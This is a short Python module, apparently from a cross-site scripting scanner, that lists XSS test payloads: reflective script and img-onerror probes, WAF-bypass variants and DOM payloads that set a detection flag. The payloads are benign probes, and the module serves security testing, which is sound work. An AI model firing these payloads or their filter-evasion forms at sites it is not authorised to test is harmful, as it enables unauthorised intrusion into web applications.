"""
xss_payloads.py – classic, WAF bypass, Base64 iframe, DOM flag payloads.

Every payload must contain '<': the reflected check relies on that to tell a
raw reflection from an HTML-escaped one.
"""
from utils import b64_iframe

# ---------- Payloads ----------
REFLECTIVE = [
    '<script>alert(1)</script>',
    '"><img src=x onerror=alert(1)>',
]

WAF_BYPASS = [
    '<script>confirm`1`</script>',
    '<img src=x onerror=alert`1`>',
    b64_iframe("alert(1)"),
]

# DOM payloads set a flag that the browser pass reads back.
# The <script> element runs in document.write sinks. A <script> inserted through
# innerHTML does not run, so the second payload uses an event handler instead.
DOM = [
    '<svg><script>window.__domxss=1</script></svg>',
    '<img src=x onerror=window.__domxss=1>',
]

ALL = REFLECTIVE + DOM

def all_payloads(include_waf: bool) -> list[str]:
    return ALL + (WAF_BYPASS if include_waf else [])
